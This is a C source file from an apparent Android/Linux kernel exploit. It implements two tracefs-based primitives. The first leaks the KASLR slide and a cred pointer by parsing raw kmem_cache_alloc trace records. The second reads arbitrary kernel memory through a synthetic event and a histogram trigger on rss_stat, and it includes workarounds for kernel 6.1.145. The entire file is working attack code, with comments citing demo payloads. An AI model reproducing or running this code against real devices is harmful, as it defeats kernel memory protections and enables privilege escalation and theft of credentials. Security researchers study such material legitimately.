/*
 * tracefs: KASLR slide leak, kmem event setup and the 99163-style kernel read.
 *
 * The device exposes kmem tracepoints to the shell domain: rss_stat/trigger is
 * writable, tracing_on is writable and every per-CPU trace_pipe_raw is
 * readable.  Two independent primitives live here:
 *
 *   leak_slide()  same-value setuid/setgid -> prepare_creds() -> kmem_cache_alloc
 *                 record in trace_pipe_raw -> call_site - link site = slide.
 *                 Verified on 6.1.145 (same path as demo-payloads/99235).
 *   kread64()     synthetic event "hbv" with nine char[] fields + hist on
 *                 rss_stat -> hbv record in /trace -> 9 bytes per fire.
 *                 Handles the 6.1.145 print_synth_event "(efault)" quirk.
 */
#include "histogram.h"

#define RING_KEEP_KB 7

void ring_grow(int kb)
{
    char b[16];

    snprintf(b, sizeof(b), "%d\n", kb);
    if (wr_file(TRACE "/buffer_size_kb", b) != 0)
        wlog("[hist] tracefs: ring not growable, staying at %ld KB\n",
             rd_num(TRACE "/buffer_size_kb"));
}

void ring_restore(void)
{
    char b[16];

    snprintf(b, sizeof(b), "%d\n", RING_KEEP_KB);
    (void)wr_file(TRACE "/buffer_size_kb", b);
}

static void kick_rss_stat(void)
{
    size_t len = 4u << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < len; i += 4096)
        p[i] = 1;
    munmap(p, len);
}

/* A short allocation burst guaranteed to hit kmem_cache_alloc records. */
static void kick_alloc(void)
{
    for (int i = 0; i < 32; i++) {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
    }
}

static int trace_has(const char *needle)
{
    static char buf[1 << 20];
    size_t tot = 0;
    int fd = open(TRACEF, O_RDONLY | O_CLOEXEC);

    if (fd < 0)
        return -1;
    while (tot < sizeof(buf) - 1) {
        ssize_t r = read(fd, buf + tot, sizeof(buf) - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    if (tot == 0)
        return 0;
    buf[tot] = 0;
    return strstr(buf, needle) != NULL;
}

static int trace_count(const char *needle)
{
    static char buf[1 << 20];
    size_t tot = 0;
    int fd = open(TRACEF, O_RDONLY | O_CLOEXEC);
    int n = 0;
    char *p;

    if (fd < 0)
        return 0;
    while (tot < sizeof(buf) - 1) {
        ssize_t r = read(fd, buf + tot, sizeof(buf) - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    buf[tot] = 0;
    for (p = buf; (p = strstr(p, needle)) != NULL; p += strlen(needle))
        n++;
    return n;
}

/*
 * Enable kmem:kmem_cache_alloc + kmem:kmalloc (+kfree) through rss_stat
 * triggers, then set rss_stat/enable=1 and force an rss_stat event.  The
 * trigger file reports EINVAL for entries it accepts on this ROM, so
 * readiness is verified by effect (kmem records in the text trace), bounded
 * by wall-clock exactly like wacom-native: only a fresh process recovers a
 * stuck tracefs, so waiting longer inside one process cannot help.
 */
int trace_enable(void)
{
    static const char *const evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:kmalloc\n",
        "enable_event:kmem:kfree\n",
    };

    (void)wr_file(RSS, "!enable_event:kmem:kmem_cache_alloc\n");
    (void)wr_file(RSS, "!enable_event:kmem:kmalloc\n");
    (void)wr_file(RSS, "!enable_event:kmem:kfree\n");
    (void)wr_file(RSS, "!disable_event:kmem:kmem_cache_alloc\n");
    (void)wr_file(RSS, "!disable_event:kmem:kmalloc\n");
    (void)wr_file(RSS, "!disable_event:kmem:kfree\n");
    for (size_t i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        (void)wr_file(RSS, evs[i]);
    (void)wr_file(ENABLE, "1\n");

    {
        long deadline = now_ms() + 500;
        int round = 0;

        while (now_ms() < deadline) {
            round++;
            (void)wr_file(TON, "0");
            (void)wr_file_trunc(TRACEF, "\n");
            (void)wr_file(TON, "1");
            kick_rss_stat();
            kick_alloc();
            usleep(60000);
            (void)wr_file(TON, "0");
            if (trace_has("kmem_cache_alloc:") == 1)
                return 0;
            usleep(140000);
        }
        wlog("[!] tracefs: no kmem records in %d rounds (rss=%d kmem=%d)\n",
             round, trace_count("rss_stat:"), trace_count("kmem_cache_alloc:"));
    }
    return -1;
}

void trace_disable_kmem(void)
{
    static const char *const rm[] = {
        "!enable_event:kmem:kmem_cache_alloc\n",
        "!enable_event:kmem:kmalloc\n",
        "!enable_event:kmem:kfree\n",
        "!disable_event:kmem:kmem_cache_alloc\n",
        "!disable_event:kmem:kmalloc\n",
        "!disable_event:kmem:kfree\n",
    };

    for (size_t i = 0; i < sizeof(rm) / sizeof(rm[0]); i++)
        (void)wr_file(RSS, rm[i]);
    /* The enable_event action leaves the kmem events enabled after the trigger
     * is removed; clear the event switches directly when shell may write them. */
    (void)wr_file(TRACE "/events/kmem/kmem_cache_alloc/enable", "0\n");
    (void)wr_file(TRACE "/events/kmem/kmalloc/enable", "0\n");
    (void)wr_file(TRACE "/events/kmem/kfree/enable", "0\n");
    (void)wr_file(ENABLE, "0\n");
    kick_rss_stat();
}

static void drain_cpu(int cpu)
{
    char path[128];
    unsigned char tmp[65536];
    int fd;
    size_t total = 0;

    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return;
    while (total < (16u << 20)) {
        ssize_t r = read(fd, tmp, sizeof(tmp));
        if (r <= 0)
            break;
        total += (size_t)r;
    }
    close(fd);
}

void trace_reset(void)
{
    (void)wr_file(TON, "0");
    (void)wr_file_trunc(TRACEF, "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
}

void trace_start(void)
{
    trace_reset();
    (void)wr_file(TON, "1");
}

void trace_stop(void)
{
    (void)wr_file(TON, "0");
}

long trace_read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    int fd;

    snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

/*
 * Walk raw trace ring pages (same layout demo-payloads/99235 verified):
 * page header commit at +8, records from +16, data payload after the 8-byte
 * header when type_len==0 (or 4+type_len*4 bytes otherwise); the event
 * payload starts with trace_entry (pid at +4), then kmem_cache_alloc's
 * call_site +8, ptr +16.
 */
int parse_kmem_leak(const unsigned char *b, size_t n, unsigned int pid,
                    unsigned long long *slide_out, unsigned long long *cred_out)
{
    size_t base;

    for (base = 0; base + 4096 <= n; base += 4096) {
        unsigned long long commit = u64le(b, base + 8);
        size_t o = base + 16;
        size_t end = base + 16 + (size_t)commit;

        if (end > base + 4096)
            end = base + 4096;
        if (end > n)
            end = n;
        while (o + 4 <= end) {
            unsigned int hdr = u32le(b, o);
            unsigned int tl = hdr & 31;
            unsigned int td = hdr >> 5;
            size_t total, p;
            int data = 0;

            if (tl == 29) {
                if (td == 0 || o + 8 > end)
                    break;
                total = 4 + (size_t)u32le(b, o + 4);
                p = o + 4;
            } else if (tl == 30 || tl == 31) {
                total = 8;
                p = o + 4;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)u32le(b, o + 4);
                data = 1;
                p = o + 8;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
                p = o + 4;
            }
            if (total < 4 || o + total > end)
                break;
            if (data && total >= 28 && p + 41 <= end) {
                unsigned int rpid = u32le(b, p + 4);

                if (rpid == pid) {
                    unsigned long long site = u64le(b, p + 8);
                    unsigned long long ptr = u64le(b, p + 16);

                    if ((site & 0x1fffffULL) == (unsigned long long)CRED_SITE_LOW21) {
                        unsigned long long slide = site - CRED_SITE_STATIC;

                        if (slide < KASLR_MAX_SLIDE &&
                            (slide & (KASLR_ALIGN - 1)) == 0 &&
                            is_kernel_ptr(ptr)) {
                            *slide_out = slide;
                            *cred_out = ptr;
                            return 0;
                        }
                    }
                }
            }
            o += total;
        }
    }
    return -1;
}

int leak_slide(unsigned long long *slide_out, unsigned long long *cred_out)
{
    uid_t ruid = 0, euid = 0, suid = 0;
    gid_t rgid = 0, egid = 0, sgid = 0;
    unsigned long long slide = 0, cred = 0;
    const size_t cap = 16u << 20;
    unsigned char *raw;
    int mypid = (int)getpid();
    int found = 0;

    if (getresuid(&ruid, &euid, &suid) != 0 ||
        getresgid(&rgid, &egid, &sgid) != 0) {
        wlog("[!] leak: getresuid/getresgid failed errno=%d\n", errno);
        return -1;
    }
    raw = malloc(cap);
    if (!raw) {
        wlog("[!] leak: out of memory\n");
        return -1;
    }
    for (int mode = 0; mode < 4 && !found; mode++) {
        trace_start();
        switch (mode) {
        case 0: (void)setuid(ruid); break;
        case 1: (void)setgid(rgid); break;
        case 2: (void)setreuid(ruid, euid); break;
        default: (void)setregid(rgid, egid); break;
        }
        trace_stop();
        for (int cpu = 0; cpu < 8 && !found; cpu++) {
            long n = trace_read_cpu(cpu, raw, cap);

            if (n > 0 &&
                parse_kmem_leak(raw, (size_t)n, (unsigned int)mypid,
                                &slide, &cred) == 0) {
                wlog("[+] tracefs: mode=%d cpu=%d bytes=%ld site=%#llx slide=%#llx\n",
                     mode, cpu, n, slide + CRED_SITE_STATIC, slide);
                found = 1;
            }
        }
        if (!found)
            usleep(20000);
    }
    free(raw);
    if (!found) {
        wlog("[!] tracefs: prepare_creds call site not found\n");
        return -1;
    }
    *slide_out = slide;
    if (cred_out)
        *cred_out = cred;
    return 0;
}

/* ------------------------------------------------------------------------
 * 99163-style kernel read: synthetic event hbv + hist on rss_stat.
 * ------------------------------------------------------------------------ */

static void fire_page(void)
{
    volatile unsigned char *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p != MAP_FAILED) {
        p[0] = 1;
        munmap((void *)p, 4096);
    }
}

static void hist_read_init(void)
{
    static int done;

    if (done)
        return;
    /* Keep the ring small for text reads; 7 KB is the boot default and the
     * verified Rust demo ran with it. */
    (void)wr_file(TRACE "/buffer_size_kb", "8\n");
    done = 1;
}

static int synth_def_ok(const char *buf, const char *name, int nfields)
{
    size_t nlen = strlen(name);
    char last[32];
    const char *p = buf;

    snprintf(last, sizeof(last), "char[] s%d", nfields - 1);
    while (*p) {
        const char *eol = strchr(p, '\n');
        size_t len = eol ? (size_t)(eol - p) : strlen(p);

        if (len > nlen + 1 && !strncmp(p, name, nlen) &&
            (p[nlen] == '\t' || p[nlen] == ' ')) {
            char line[1024];
            size_t copy = len < sizeof(line) - 1 ? len : sizeof(line) - 1;

            memcpy(line, p, copy);
            line[copy] = 0;
            if (strstr(line, "char[] s0") && strstr(line, last))
                return 1;
        }
        if (!eol)
            break;
        p = eol + 1;
    }
    return 0;
}

/* Create the synthetic event if it is not already the expected definition.
 * An aborted earlier run can leave hbv busy (delete returns EBUSY); accept it
 * when the stored definition has the required char[] fields. */
static int synth_ensure(const char *name, int nfields)
{
    char def[512], existing[4096], tag[40];
    size_t n = 0;

    snprintf(tag, sizeof(tag), "!%s", name);
    if (rd_file(SYN, existing, sizeof(existing)) == 0 &&
        synth_def_ok(existing, name, nfields))
        return 0;
    (void)wr_file(SYN, tag);
    n += (size_t)snprintf(def + n, sizeof(def) - n, "%s ", name);
    for (int i = 0; i < nfields; i++)
        n += (size_t)snprintf(def + n, sizeof(def) - n, "char[] s%d%s",
                              i, i == nfields - 1 ? "" : " ");
    if (wr_file(SYN, def) == 0)
        return 0;
    if (rd_file(SYN, existing, sizeof(existing)) == 0 &&
        synth_def_ok(existing, name, nfields))
        return 0;
    return -1;
}

/*
 * Parse one hbv record.  6.1.145 prints dynamic string fields as
 *   sN=(efault)<raw byte>sN+1=(efault)<raw byte>...
 * with no separator; standard kernels print "sN=<raw> sN+1=<raw>".  Taking
 * the first byte between s<i>= and the next key handles both.
 */
static int parse_synth_fields(const char *trace, const char *marker,
                              unsigned char *out, int n)
{
    const char *m = NULL, *q, *p;
    int i;
    const int want_pid = (int)getpid();

    /* Use the newest record emitted by THIS task.  The trace text keeps old
     * ring entries until they are overwritten, so a record left by another
     * process must never be mistaken for the current read; the line's
     * TASK-PID field (the digits before " [CPU]") identifies the emitter. */
    for (q = trace; (q = strstr(q, marker)) != NULL; q++) {
        const char *ls = q;
        const char *br, *e, *d;
        int pid = -1;

        while (ls > trace && ls[-1] != '\n')
            ls--;
        br = memchr(ls, '[', (size_t)(q - ls));
        if (br) {
            e = br;
            while (e > ls && e[-1] == ' ')
                e--;
            d = e;
            while (d > ls && d[-1] >= '0' && d[-1] <= '9')
                d--;
            if (d < e) {
                long v = 0;

                for (; d < e; d++)
                    v = v * 10 + (*d - '0');
                pid = (int)v;
            }
        }
        if (pid == want_pid)
            m = q;
    }
    if (!m)
        return -1;
    p = m + strlen(marker);
    for (i = 0; i < n; i++) {
        char key[16], nextkey[20];
        const char *k, *z, *ve;
        size_t klen, nlen;
        int bogus = 0;

        klen = (size_t)snprintf(key, sizeof(key), "s%d=", i);
        k = strstr(p, key);
        if (!k)
            return -1;
        k += klen;
        if (!strncmp(k, "(efault)", 8)) {
            k += 8;
            bogus = 1;
        }
        if (i < n - 1) {
            nlen = (size_t)snprintf(nextkey, sizeof(nextkey), "s%d=", i + 1);
            (void)nlen;
            z = strstr(k, nextkey);
            if (!z)
                return -1;
            ve = z;
            if (!bogus && ve > k && ve[-1] == ' ')
                ve--;
            out[i] = (ve > k) ? (unsigned char)*k : 0;
            p = z;
        } else {
            z = strchr(k, '\n');
            ve = z ? z : k + strlen(k);
            if (!bogus && ve > k && ve[-1] == ' ')
                ve--;
            out[i] = (ve > k) ? (unsigned char)*k : 0;
        }
    }
    return 0;
}

static int read_trace_text(char *buf, size_t cap)
{
    int fd = open(TRACEF, O_RDONLY | O_CLOEXEC);
    size_t tot = 0;

    if (fd < 0)
        return -1;
    while (tot < cap - 1) {
        ssize_t r = read(fd, buf + tot, cap - 1 - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    buf[tot] = 0;
    return tot > 0 ? (int)tot : -1;
}

int kread_batch(unsigned long long addr, unsigned char out[KR_FIELDS])
{
    char hist[768], del[800];
    char *trace;
    int got = -1;
    size_t n;

    hist_read_init();
    if (synth_ensure(KR_SYNTH, KR_FIELDS) != 0) {
        wlog("[!] kread: cannot create synthetic %s errno=%d\n", KR_SYNTH, errno);
        return -1;
    }
    n = (size_t)snprintf(hist, sizeof(hist), "hist:keys=common_pid");
    for (int i = 0; i < KR_FIELDS; i++)
        n += (size_t)snprintf(hist + n, sizeof(hist) - n, ":p%d=0x%llx",
                              i, addr + (unsigned long long)i);
    n += (size_t)snprintf(hist + n, sizeof(hist) - n,
                          ":onmatch(kmem.rss_stat).%s($p0,$p1,$p2,$p3,$p4,$p5,$p6,$p7,$p8)"
                          " if common_pid == %d", KR_SYNTH, (int)getpid());

    /* The rss_stat trigger file reports EINVAL for entries it accepts; only
     * the hist write result matters. */
    (void)wr_file(RSS, "enable_event:synthetic:hbv");
    if (wr_file(RSS, hist) == 0) {
        trace_reset();
        (void)wr_file(ENABLE, "1\n");
        (void)wr_file(TON, "1\n");
        fire_page();
        (void)wr_file(ENABLE, "0\n");
        (void)wr_file(TON, "0\n");

        trace = malloc(1u << 20);
        if (trace && read_trace_text(trace, 1u << 20) > 0) {
            if (parse_synth_fields(trace, "hbv: ", out, KR_FIELDS) == 0)
                got = 0;
        }
        free(trace);
    }

    snprintf(del, sizeof(del), "!%s", hist);
    (void)wr_file(RSS, "!enable_event:synthetic:hbv");
    (void)wr_file(RSS, del);
    (void)wr_file(RSS, "!disable_event:synthetic:hbv");
    return got;
}

int kread64(unsigned long long addr, unsigned long long *out)
{
    unsigned char b[KR_FIELDS];

    for (int t = 0; t < 4; t++) {
        if (kread_batch(addr, b) == 0) {
            unsigned long long v = 0;

            for (int i = 0; i < 8; i++)
                v |= (unsigned long long)b[i] << (8 * i);
            *out = v;
            return 0;
        }
        usleep(20000);
    }
    return -1;
}

int kread_bytes(unsigned long long addr, unsigned char *out, int len)
{
    int off = 0;

    while (off < len) {
        unsigned char b[KR_FIELDS];
        int chunk = len - off > KR_FIELDS ? KR_FIELDS : len - off;

        if (kread_batch(addr + (unsigned long long)off, b) != 0)
            return -1;
        memcpy(out + off, b, (size_t)chunk);
        off += chunk;
    }
    return 0;
}

int kread_str(unsigned long long addr, char *out, int len)
{
    unsigned char b[KR_FIELDS];
    int i;

    for (int t = 0; t < 4; t++) {
        if (kread_batch(addr, b) == 0) {
            for (i = 0; i < KR_FIELDS && i < len - 1; i++)
                out[i] = (char)b[i];
            out[i] = 0;
            return 0;
        }
        usleep(20000);
    }
    return -1;
}

/* A killed run can leave the unnamed read histogram behind, which makes every
 * later kread fail; re-issue its own normalised command with '!' to drop it. */
void clean_hbv_hist(void)
{
    static char tb[8192], cmd[8500];
    char *line, *end;

    if (rd_file(RSS, tb, sizeof(tb)) > 0) {
        line = strstr(tb, "hist:keys=common_pid");
        if (line) {
            end = strchr(line, '\n');
            if (end)
                *end = 0;
            end = strstr(line, " [active]");
            if (end)
                *end = 0;
            snprintf(cmd, sizeof(cmd), "!%s", line);
            (void)wr_file(RSS, "!enable_event:synthetic:hbv");
            (void)wr_file(RSS, "!disable_event:synthetic:hbv");
            (void)wr_file(RSS, cmd);
        }
    }
    (void)wr_file(RSS, "!enable_event:synthetic:hbv");
    (void)wr_file(RSS, "!disable_event:synthetic:hbv");
    (void)wr_file(SYN, "!hbv");
}
